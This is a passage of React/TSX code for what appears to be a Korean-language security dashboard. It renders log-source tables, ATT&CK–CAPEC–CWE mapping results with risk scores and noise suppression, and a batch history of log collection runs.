                              `[${col.id}] ${col.vendor} ${col.fileFormat.toUpperCase()} 로그 분석`
                            )
                          }
                          className="inline-flex items-center gap-1 px-2.5 py-1 text-[11px] font-semibold rounded bg-blue-600 text-white hover:bg-blue-700 disabled:opacity-60"
                        >
                          {isRunningThis ? (
                            <Loader2 className="w-3 h-3 animate-spin" />
                          ) : (
                            <Play className="w-3 h-3" />
                          )}
                          <span>즉시 분석</span>
                        </button>
                        <button
                          type="button"
                          onClick={() => openEditForm(col)}
                          className="p-1.5 rounded border border-slate-200 dark:border-slate-700 text-slate-600 dark:text-slate-300 hover:bg-slate-100 dark:hover:bg-slate-800"
                          title="로그 소스·포맷 편집"
                        >
                          <Edit3 className="w-3.5 h-3.5" />
                        </button>
                        {col.id.startsWith('COL-CUST-') && (
                          <button
                            type="button"
                            onClick={() => handleDeleteCollector(col.id)}
                            className="p-1.5 rounded border border-slate-200 dark:border-slate-700 text-red-600 dark:text-red-400 hover:bg-red-50 dark:hover:bg-red-950/40"
                            title="커스텀 로그 소스 삭제"
                          >
                            <Trash2 className="w-3.5 h-3.5" />
                          </button>
                        )}
                      </div>
                    </td>
                  </tr>
                );
              })}
              {filteredCollectors.length === 0 && (
                <tr>
                  <td colSpan={6} className="px-4 py-10 text-center text-xs text-slate-500 dark:text-slate-400">
                    등록된 로그 소스가 없습니다. 상단에서 로그 파일을 업로드하거나
                    <span className="font-semibold text-slate-700 dark:text-slate-300"> 새 로그 소스 등록</span>으로
                    장비별 로그 포맷을 추가하세요.
                  </td>
                </tr>
              )}
            </tbody>
          </table>
        </div>
      </div>

      {/* Mapped Pipeline Output & Batch History */}
      <div className="grid grid-cols-1 xl:grid-cols-12 gap-4 items-start">
        {/* Mapped Events */}
        <div className="xl:col-span-8 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg overflow-hidden">
          <div className="px-4 py-3 border-b border-slate-200 dark:border-slate-800 flex flex-wrap items-center justify-between gap-2">
            <div>
              <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
                최근 로그 분석 및 ATT&amp;CK · CAPEC · CWE 매핑 결과 ({recentMappedEvents.length})
              </h3>
              <p className="text-[11px] text-slate-500 dark:text-slate-400">
                로그 소스·포맷과 자산 가중치를 기준으로 정규화 및 위험 점수를 산출한 결과입니다.
              </p>
            </div>
            <button
              type="button"
              onClick={onNavigateToNavigator}
              className="inline-flex items-center gap-1 text-xs font-medium text-blue-600 dark:text-blue-400 hover:underline"
            >
              <span>히트맵에서 매핑 분포 보기</span>
              <ArrowRight className="w-3.5 h-3.5" />
            </button>
          </div>

          <div className="overflow-x-auto">
            <table className="w-full text-left border-collapse">
              <thead>
                <tr className="bg-slate-50 dark:bg-slate-800/60 border-b border-slate-200 dark:border-slate-800 text-[11px] font-semibold text-slate-600 dark:text-slate-300">
                  <th className="py-2.5 px-3 whitespace-nowrap">로그 소스 · 포맷</th>
                  <th className="py-2.5 px-3 whitespace-nowrap">자산 · IP</th>
                  <th className="py-2.5 px-3 whitespace-nowrap">매핑 결과 (ATT&amp;CK → CAPEC → CWE)</th>
                  <th className="py-2.5 px-3 min-w-[200px]">정규화 로그 · 분석</th>
                  <th className="py-2.5 px-3 text-right whitespace-nowrap">위험도</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-200 dark:divide-slate-800 text-xs">
                {recentMappedEvents.map((evt) => {
                  const asset = MONITORED_ASSETS.find((a) => a.id === evt.assetId);
                  const tactic = ATTACK_TACTICS.find((t) => t.id === evt.tacticId);
                  return (
                    <tr
                      key={evt.id}
                      className={`align-top ${
                        evt.suppressedAsNoise
                          ? 'bg-slate-50/60 dark:bg-slate-900/40 opacity-75'
                          : 'hover:bg-slate-50 dark:hover:bg-slate-800/30'
                      }`}
                    >
                      <td className="py-3 px-3 space-y-0.5 max-w-[240px]">
                        <div className="font-semibold text-slate-900 dark:text-slate-100 truncate">
                          {evt.deviceVendor || evt.deviceCategory}
                        </div>
                        <div className="font-mono text-[10px] text-slate-500 dark:text-slate-400 truncate">
                          {evt.sourceType} · {evt.connectorId ?? 'manual-upload'}
                        </div>
                        <div className="font-mono text-[10px] text-slate-400 tabular-nums">
                          {evt.timestamp.slice(5, 19).replace('T', ' ')}
                        </div>
                      </td>

                      <td className="py-3 px-3 whitespace-nowrap">
                        <div className="font-medium text-slate-900 dark:text-slate-100">
                          {asset?.name ?? evt.assetId}
                        </div>
                        <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400">
                          {evt.sourceIp}
                        </div>
                      </td>

                      <td className="py-3 px-3 whitespace-nowrap">
                        <div className="font-mono font-semibold text-blue-700 dark:text-blue-400">
                          {evt.attackId} → {evt.capecId}
                        </div>
                        <div className="text-[11px] text-slate-500 dark:text-slate-400">
                          {tactic?.nameKo ?? evt.tacticId} · {evt.cweId}
                        </div>
                      </td>

                      <td className="py-3 px-3 space-y-1">
                        <div className="font-mono text-[11px] text-slate-700 dark:text-slate-300 bg-slate-100 dark:bg-slate-800/80 px-2 py-1 rounded break-all">
                          {evt.rawLog}
                        </div>
                        <div className="text-[11px] text-slate-600 dark:text-slate-400">
                          {evt.reasoningKo}
                        </div>
                        {evt.suppressedAsNoise && (
                          <div className="inline-flex items-center gap-1 text-[11px] text-emerald-700 dark:text-emerald-400 font-medium">
                            <ShieldCheck className="w-3.5 h-3.5" />
                            <span>오탐 억제: {evt.suppressionReason}</span>
                          </div>
                        )}
                      </td>

                      <td className="py-3 px-3 text-right whitespace-nowrap font-mono tabular-nums">
                        <div
                          className={`text-sm font-semibold ${
                            evt.suppressedAsNoise
                              ? 'text-slate-500 dark:text-slate-400'
                              : evt.assetRiskScore >= 12
                              ? 'text-red-700 dark:text-red-400'
                              : 'text-amber-700 dark:text-amber-400'
                          }`}
                        >
                          {evt.assetRiskScore.toFixed(1)}
                        </div>
                        <div className="text-[10px] text-slate-500 dark:text-slate-400">
                          {evt.suppressedAsNoise ? '억제됨' : `${evt.confidence}% 신뢰`}
                        </div>
                      </td>
                    </tr>
                  );
                })}
                {recentMappedEvents.length === 0 && (
                  <tr>
                    <td colSpan={5} className="px-4 py-10 text-center text-xs text-slate-500 dark:text-slate-400">
                      아직 분석된 로그가 없습니다. 로그 파일을 업로드하거나 등록된 로그 소스를 분석하면
                      ATT&amp;CK · CAPEC · CWE 매핑 결과가 여기에 표시됩니다.
                    </td>
                  </tr>
                )}
              </tbody>
            </table>
          </div>
        </div>

        {/* Batch History by Collector Configuration */}
        <div className="xl:col-span-4 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg overflow-hidden">
          <div className="px-4 py-3 border-b border-slate-200 dark:border-slate-800 flex items-center justify-between">
            <div className="flex items-center gap-1.5 text-sm font-semibold text-slate-900 dark:text-slate-100">
              <Database className="w-4 h-4 text-blue-600" />
              <span>수집 실행 배치 이력 ({batches.length})</span>
            </div>
          </div>

          <div className="divide-y divide-slate-200 dark:divide-slate-800 max-h-[540px] overflow-y-auto">
            {batches.map((b) => (
              <div key={b.id} className="p-3.5 space-y-1 text-xs">
                <div className="flex items-center justify-between gap-2">
                  <span className="font-semibold text-slate-900 dark:text-slate-100 truncate">
                    {b.name}
                  </span>
                  <span className="font-mono text-[11px] text-blue-700 dark:text-blue-400 shrink-0">
                    {b.collectionMode === 'realtime' ? '실시간' : '기간/배치'}
                  </span>
                </div>
                {b.connectorSummary && (
                  <div className="font-mono text-[11px] text-slate-600 dark:text-slate-300">
                    로그 소스: {b.connectorSummary}
                  </div>
                )}
                <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400 tabular-nums">
                  기간: {b.periodStart.slice(0, 16).replace('T', ' ')} ~ {b.periodEnd.slice(0, 16).replace('T', ' ')}
                </div>
                <div className="text-[11px] text-slate-600 dark:text-slate-400">
                  장비군: {b.deviceCategories.join(' · ')}
                </div>
                <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400 tabular-nums">
                  수집 {b.totalLines}건 · 활성 {b.activeCount}건 · 억제 {b.suppressedCount}건
                </div>
              </div>
            ))}
            {batches.length === 0 && (
              <div className="p-6 text-center text-xs text-slate-500 dark:text-slate-400">
                분석 배치 이력이 없습니다. 로그 파일을 업로드하면 배치가 생성됩니다.
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
};
